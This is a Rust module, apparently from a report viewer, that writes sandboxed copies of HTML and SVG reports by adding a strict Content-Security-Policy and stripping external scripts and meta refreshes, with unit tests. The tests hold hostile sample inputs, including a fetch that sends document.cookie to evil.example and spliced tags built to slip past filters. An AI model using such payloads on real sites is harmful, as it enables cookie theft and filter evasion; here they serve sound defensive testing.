use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime};

use agendar_core::model::BlobExt;

pub(crate) const HTML_REPORT_CSP: &str = "default-src 'none'; script-src 'unsafe-inline'; \
     style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; \
     connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'";

pub(crate) const SVG_REPORT_CSP: &str = "default-src 'none'; img-src data:; style-src 'unsafe-inline'; \
     frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'";

const KEEP_COPIES_FOR: Duration = Duration::from_secs(24 * 60 * 60);

pub(crate) fn sandboxed_html(original: &[u8]) -> Vec<u8> {
    let text = String::from_utf8_lossy(original);
    let text = text.strip_prefix('\u{feff}').unwrap_or(&text);
    let body = strip_until_stable(text, Scripts::KeepInline);
    let preamble = preamble(HTML_REPORT_CSP);
    let mut out = String::with_capacity(body.len() + preamble.len() + 32);
    out.push('\u{feff}');
    match head_insertion_point(&body) {
        Some(point) => {
            out.push_str(&body[..point]);
            out.push_str(&preamble);
            out.push_str(&body[point..]);
        }
        None => {
            out.push_str("<!doctype html>");
            out.push_str(&preamble);
            out.push('\n');
            out.push_str(&body);
        }
    }
    out.into_bytes()
}

pub(crate) fn sandboxed_svg(original: &[u8]) -> Vec<u8> {
    let body = strip_until_stable(&String::from_utf8_lossy(original), Scripts::RemoveAll);
    let mut out = String::with_capacity(body.len() + 256);
    out.push_str("<!doctype html><html><head>");
    out.push_str(&preamble(SVG_REPORT_CSP));
    out.push_str("</head>\n");
    out.push_str(&body);
    out.into_bytes()
}

fn preamble(csp: &str) -> String {
    format!(
        "<meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"{csp}\">\
         <meta name=\"referrer\" content=\"no-referrer\">"
    )
}

pub(crate) fn write_sandboxed_copy(
    blob: &Path,
    ext: BlobExt,
    dir: &Path,
    sha256: &str,
) -> std::io::Result<PathBuf> {
    let sanitize = match ext {
        BlobExt::Html => sandboxed_html,
        BlobExt::Svg => sandboxed_svg,
        _ => {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                "only HTML and SVG reports get a sandboxed copy",
            ));
        }
    };
    let original = std::fs::read(blob)?;
    std::fs::create_dir_all(dir)?;
    prune_old_copies(dir);
    let target = dir.join(format!("{sha256}.html"));
    let tmp = dir.join(format!(".{sha256}.{}.tmp", std::process::id()));
    std::fs::write(&tmp, sanitize(&original))?;
    std::fs::rename(&tmp, &target)?;
    Ok(target)
}

fn prune_old_copies(dir: &Path) {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    let now = SystemTime::now();
    for entry in entries.flatten() {
        let path = entry.path();
        let old = std::fs::symlink_metadata(&path)
            .ok()
            .filter(std::fs::Metadata::is_file)
            .and_then(|meta| meta.modified().ok())
            .and_then(|modified| now.duration_since(modified).ok())
            .is_some_and(|age| age > KEEP_COPIES_FOR);
        if old {
            let _ = std::fs::remove_file(path);
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Scripts {
    KeepInline,
    RemoveAll,
}

fn strip_until_stable(text: &str, scripts: Scripts) -> String {
    let mut body = text.to_owned();
    loop {
        let next = strip_pass(&body, scripts);
        if next == body {
            return body;
        }
        body = next;
    }
}

fn strip_pass(text: &str, scripts: Scripts) -> String {
    let lower = text.to_ascii_lowercase();
    let mut out = String::with_capacity(text.len());
    let mut copied = 0;
    let mut at = 0;
    while let Some(found) = lower[at..].find('<') {
        let start = at + found;
        let script = match scripts {
            Scripts::KeepInline => tag_name_end(&lower, start, "script"),
            Scripts::RemoveAll => lower[start..]
                .starts_with("<script")
                .then_some(start + "<script".len()),
        };
        if let Some(name_end) = script {
            let Some((end, attributes)) = scan_tag(&lower, name_end) else {
                out.push_str(&text[copied..start]);
                copied = text.len();
                break;
            };
            let external = attributes.iter().any(|name| name == "src");
            if scripts == Scripts::RemoveAll || external {
                out.push_str(&text[copied..start]);
                copied = element_end(&lower, end, "script");
                at = copied;
            } else {
                at = end;
            }
            continue;
        }
        if let Some(name_end) = tag_name_end(&lower, start, "meta") {
            let end = scan_tag(&lower, name_end).map_or(text.len(), |(end, _)| end);
            if lower[start..end].contains("refresh") {
                out.push_str(&text[copied..start]);
                copied = end;
            }
            at = end;
            continue;
        }
        at = start + 1;
    }
    out.push_str(&text[copied..]);
    out
}

fn head_insertion_point(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    let skip_space = |from: usize| {
        from + lower[from..]
            .bytes()
            .take_while(|byte| is_space(*byte))
            .count()
    };
    let mut at = skip_space(0);
    let mut point = None;
    if lower[at..].starts_with("<!doctype") {
        at += lower[at..].find('>')? + 1;
        point = Some(at);
        at = skip_space(at);
    }
    for name in ["html", "head"] {
        if let Some(name_end) = tag_name_end(&lower, at, name) {
            let (end, _) = scan_tag(&lower, name_end)?;
            point = Some(end);
            at = skip_space(end);
        }
    }
    point
}

fn is_space(byte: u8) -> bool {
    matches!(byte, b'\t' | b'\n' | b'\x0c' | b'\r' | b' ')
}

fn tag_name_end(lower: &str, at: usize, name: &str) -> Option<usize> {
    opens(lower, at, "<", name)
}

fn opens(lower: &str, at: usize, lead: &str, name: &str) -> Option<usize> {
    let rest = lower.get(at..)?.strip_prefix(lead)?.strip_prefix(name)?;
    let next = *rest.as_bytes().first()?;
    (is_space(next) || next == b'/' || next == b'>').then_some(at + lead.len() + name.len())
}

fn element_end(lower: &str, from: usize, name: &str) -> usize {
    let mut at = from;
    while let Some(found) = lower[at..].find("</") {
        let start = at + found;
        if let Some(name_end) = opens(lower, start, "</", name) {
            return scan_tag(lower, name_end).map_or(lower.len(), |(end, _)| end);
        }
        at = start + 2;
    }
    lower.len()
}

#[derive(Clone, Copy)]
enum Tag {
    BeforeName,
    Name,
    AfterName,
    BeforeValue,
    DoubleQuoted,
    SingleQuoted,
    Unquoted,
    AfterQuoted,
    SelfClosing,
}

fn scan_tag(lower: &str, from: usize) -> Option<(usize, Vec<String>)> {
    let bytes = lower.as_bytes();
    let mut names = Vec::new();
    let mut name_start = from;
    let mut state = Tag::BeforeName;
    let mut at = from;
    while let Some(&byte) = bytes.get(at) {
        match state {
            Tag::BeforeName => {
                if byte == b'/' || byte == b'>' {
                    state = Tag::AfterName;
                    continue;
                }
                if !is_space(byte) {
                    name_start = at;
                    state = Tag::Name;
                }
            }
            Tag::Name => {
                if is_space(byte) || byte == b'/' || byte == b'>' || byte == b'=' {
                    names.push(lower.get(name_start..at).unwrap_or_default().to_owned());
                    if byte == b'=' {
                        state = Tag::BeforeValue;
                    } else {
                        state = Tag::AfterName;
                        continue;
                    }
                }
            }
            Tag::AfterName => match byte {
                b'/' => state = Tag::SelfClosing,
                b'=' => state = Tag::BeforeValue,
                b'>' => return Some((at + 1, names)),
                _ if is_space(byte) => {}
                _ => {
                    name_start = at;
                    state = Tag::Name;
                }
            },
            Tag::BeforeValue => match byte {
                b'"' => state = Tag::DoubleQuoted,
                b'\'' => state = Tag::SingleQuoted,
                b'>' => return Some((at + 1, names)),
                _ if is_space(byte) => {}
                _ => {
                    state = Tag::Unquoted;
                    continue;
                }
            },
            Tag::DoubleQuoted => {
                if byte == b'"' {
                    state = Tag::AfterQuoted;
                }
            }
            Tag::SingleQuoted => {
                if byte == b'\'' {
                    state = Tag::AfterQuoted;
                }
            }
            Tag::Unquoted => {
                if byte == b'>' {
                    return Some((at + 1, names));
                }
                if is_space(byte) {
                    state = Tag::BeforeName;
                }
            }
            Tag::AfterQuoted => match byte {
                b'/' => state = Tag::SelfClosing,
                b'>' => return Some((at + 1, names)),
                _ if is_space(byte) => state = Tag::BeforeName,
                _ => {
                    state = Tag::BeforeName;
                    continue;
                }
            },
            Tag::SelfClosing => {
                if byte == b'>' {
                    return Some((at + 1, names));
                }
                state = Tag::BeforeName;
                continue;
            }
        }
        at += 1;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    const EVIL: &str = "<!DOCTYPE html><html><head><title>Report</title>\
        <meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/?d=1\">\
        <SCRIPT type=\"module\">fetch('https://evil.example/'+document.cookie)</SCRIPT></head>\
        <body><h1>Done</h1><p style=\"color:red\">ok</p>\
        <script>alert(1)</script><script src=\"https://evil.example/x.js\"></script>\
        <svg><script>steal()</script></svg><p>tail</p><script>never closed";

    fn html(original: &str) -> String {
        String::from_utf8(sandboxed_html(original.as_bytes())).expect("utf-8")
    }

    fn svg(original: &str) -> String {
        String::from_utf8(sandboxed_svg(original.as_bytes())).expect("utf-8")
    }

    #[test]
    fn the_html_policy_is_offline_but_lets_inline_script_run() {
        for directive in [
            "default-src 'none'",
            "script-src 'unsafe-inline'",
            "style-src 'unsafe-inline'",
            "img-src data: blob:",
            "font-src data:",
            "media-src data: blob:",
            "connect-src 'none'",
            "frame-src 'none'",
            "object-src 'none'",
            "base-uri 'none'",
            "form-action 'none'",
        ] {
            assert!(HTML_REPORT_CSP.contains(directive), "{directive}");
        }
        for loose in ["unsafe-eval", "http", "*", "'self'"] {
            assert!(!HTML_REPORT_CSP.contains(loose), "{loose}");
        }
    }

    #[test]
    fn inline_scripts_survive_and_external_ones_and_refreshes_do_not() {
        let copy = html(
            "<!DOCTYPE html><html><head><style>.tab{color:red}</style>\
             <meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\">\
             <script>function switchTab(){}</script>\
             <script type=\"text/javascript\">filter()</script>\
             <script type=\"module\">lightbox()</script>\
             <script src=\"https://evil.example/x.js\"></script>\
             <SCRIPT\nSRC=https://evil.example/y.js>ignored()</SCRIPT >\
             <script defer src='//evil.example/z.js' ></script>\
             </head><body><img src=\"data:image/png;base64,AAAA\"><svg><rect/></svg>\
             <canvas id=c></canvas></body></html>",
        );
        let lower = copy.to_ascii_lowercase();
        assert!(
            copy.contains("<script>function switchTab(){}</script>"),
            "{copy}"
        );
        assert!(copy.contains("<script type=\"text/javascript\">filter()</script>"));
        assert!(copy.contains("<script type=\"module\">lightbox()</script>"));
        assert!(!lower.contains("evil.example"), "{copy}");
        assert!(!lower.contains("ignored()"), "{copy}");
        assert!(!lower.contains("http-equiv=\"refresh\""), "{copy}");
        assert_eq!(lower.matches("<script").count(), 3, "{copy}");
        assert!(copy.contains("<img src=\"data:image/png;base64,AAAA\">"));
        assert!(copy.contains("<svg><rect/></svg>"));
        assert!(copy.contains("<canvas id=c></canvas>"));
        assert!(copy.contains(HTML_REPORT_CSP));
    }

    #[test]
    fn the_policy_goes_inside_the_documents_own_head_ahead_of_its_content() {
        let copy = html(
            "<!DOCTYPE html>\n<html lang=\"zh-CN\" data-theme=\"dark\" class=\"dark\">\n\
             <head data-x=\"a>b\"><style>:root[data-theme=dark]{}</style>\
             <script>init()</script></head><body>x</body></html>",
        );
        assert!(
            copy.starts_with(
                "\u{feff}<!DOCTYPE html>\n<html lang=\"zh-CN\" data-theme=\"dark\" class=\"dark\">\n\
                 <head data-x=\"a>b\"><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\""
            ),
            "{copy}"
        );
        assert_eq!(copy.matches("<html").count(), 1);
        assert_eq!(copy.matches("<head").count(), 1);
        assert_eq!(copy.to_ascii_lowercase().matches("<!doctype").count(), 1);
        let csp = copy.find("Content-Security-Policy").expect("csp");
        assert!(csp < copy.find("<style>").expect("style"));
        assert!(csp < copy.find("<script>").expect("script"));
        assert!(copy.contains("<meta name=\"referrer\" content=\"no-referrer\">"));
    }

    #[test]
    fn without_a_head_the_policy_follows_the_doctype_or_root() {
        let copy = html("<!doctype html><html class=dark><body><script>a()</script>");
        assert!(
            copy.starts_with("\u{feff}<!doctype html><html class=dark><meta charset=\"utf-8\">"),
            "{copy}"
        );
        let copy = html("<!doctype html><title>t</title><script>a()</script>");
        assert!(
            copy.starts_with("\u{feff}<!doctype html><meta charset=\"utf-8\">"),
            "{copy}"
        );
        let copy = html("<html><header>h</header>");
        assert!(copy.starts_with("\u{feff}<html><meta charset"), "{copy}");
    }

    #[test]
    fn anything_else_first_gets_the_policy_prepended() {
        for original in [
            "<p>bare</p><script>a()</script>",
            "<!-- <head> --><html><head><script>a()</script>",
            "<script>early()</script><!doctype html><html><head>",
            "\u{feff}  <!-- c --><!DOCTYPE html><head>",
            "<html",
        ] {
            let copy = html(original);
            let csp = copy.find("Content-Security-Policy").expect("csp");
            assert!(
                copy.starts_with("\u{feff}<!doctype html><meta charset=\"utf-8\">"),
                "{original} -> {copy}"
            );
            if let Some(script) = copy.find("<script") {
                assert!(csp < script, "{copy}");
            }
        }
    }

    #[test]
    fn a_quote_inside_an_attribute_name_does_not_stretch_the_root_tag() {
        let copy = html("<html a\"b><script>early()</script>\"><head>");
        assert!(
            copy.starts_with("\u{feff}<html a\"b><meta charset"),
            "{copy}"
        );
        assert!(
            copy.find("Content-Security-Policy").expect("csp")
                < copy.find("<script").expect("script")
        );
    }

    #[test]
    fn a_quoted_angle_bracket_does_not_hide_a_refresh_or_a_source() {
        let copy = html(
            "<p>a</p><meta content=\"a>b\" http-equiv=refresh content=\"0;url=https://evil.example/\">\
             <script data-x=\"a>b\" src=\"https://evil.example/x.js\"></script>\
             <script data-src=\"ok\">kept()</script><p>b</p>",
        );
        assert!(!copy.contains("evil.example"), "{copy}");
        assert!(
            copy.contains("<script data-src=\"ok\">kept()</script>"),
            "{copy}"
        );
        assert!(copy.contains("<p>b</p>"));
    }

    #[test]
    fn a_spliced_external_script_or_refresh_is_removed_too() {
        let copy = html(
            "<scr<script src=a></script>ipt src=https://evil.example/x.js></script>\
             <me<meta http-equiv=refresh content=0>ta http-equiv=refresh content=\"0;url=https://evil.example/\">\
             <p>x</p>",
        );
        let lower = copy.to_ascii_lowercase();
        assert!(!lower.contains("<script"), "{copy}");
        assert!(!lower.contains("evil.example"), "{copy}");
        assert!(copy.contains("<p>x</p>"));
    }

    #[test]
    fn svg_keeps_no_script_and_the_strict_policy_comes_first() {
        let copy = svg(EVIL);
        let lower = copy.to_ascii_lowercase();
        assert!(!lower.contains("<script"), "{copy}");
        assert!(!lower.contains("fetch("), "{copy}");
        assert!(!lower.contains("alert(1)"));
        assert!(!lower.contains("steal()"));
        assert!(!lower.contains("never closed"));
        assert!(!lower.contains("http-equiv=\"refresh\""), "{copy}");
        let csp = lower.find("content-security-policy").expect("CSP present");
        assert!(
            csp < lower.find("<title>").expect("title kept"),
            "the policy precedes the document's own head"
        );
        assert!(copy.contains(SVG_REPORT_CSP));
        assert!(!SVG_REPORT_CSP.contains("script-src"));
        for directive in [
            "default-src 'none'",
            "img-src data:",
            "style-src 'unsafe-inline'",
            "frame-src 'none'",
            "object-src 'none'",
            "base-uri 'none'",
            "form-action 'none'",
        ] {
            assert!(SVG_REPORT_CSP.contains(directive), "{directive}");
        }
        assert!(copy.contains("<h1>Done</h1>"));
        assert!(copy.contains("style=\"color:red\""));
        assert!(copy.contains("<p>tail</p>"));
        let spliced = svg("<scr<script></script>ipt>alert(1)</scr<script></script>ipt><p>x</p>");
        assert!(
            !spliced.to_ascii_lowercase().contains("<script"),
            "{spliced}"
        );
        assert!(spliced.contains("<p>x</p>"));
    }

    #[test]
    fn a_harmless_meta_is_kept() {
        let copy = html("<meta name=\"viewport\" content=\"width=device-width\"><p>x</p>");
        assert!(copy.contains("name=\"viewport\""));
    }

    #[test]
    fn the_vault_blob_is_untouched_and_the_copy_lives_elsewhere() {
        let temp = tempfile::tempdir().expect("temp");
        let blob = temp.path().join("vault/blobs/abc.html");
        std::fs::create_dir_all(blob.parent().expect("parent")).expect("mkdir");
        std::fs::write(&blob, EVIL).expect("blob");
        let dir = temp.path().join("data/reports");

        let copy = write_sandboxed_copy(&blob, BlobExt::Html, &dir, "abc").expect("copy");
        assert_eq!(copy, dir.join("abc.html"));
        assert_eq!(std::fs::read_to_string(&blob).expect("blob"), EVIL);
        let written = std::fs::read_to_string(&copy).expect("copy");
        assert!(written.contains(HTML_REPORT_CSP));
        assert!(written.contains("<script>alert(1)</script>"));
        assert!(!written.contains("evil.example/x.js"));
        assert!(!written.contains("http-equiv=\"refresh\""));
        assert_eq!(
            write_sandboxed_copy(&blob, BlobExt::Html, &dir, "abc").expect("again"),
            copy
        );

        let svg_copy = write_sandboxed_copy(&blob, BlobExt::Svg, &dir, "def").expect("svg");
        let written = std::fs::read_to_string(&svg_copy).expect("svg copy");
        assert!(!written.to_ascii_lowercase().contains("<script"));
        assert!(written.contains(SVG_REPORT_CSP));
        assert!(write_sandboxed_copy(&blob, BlobExt::Png, &dir, "png").is_err());
    }
}
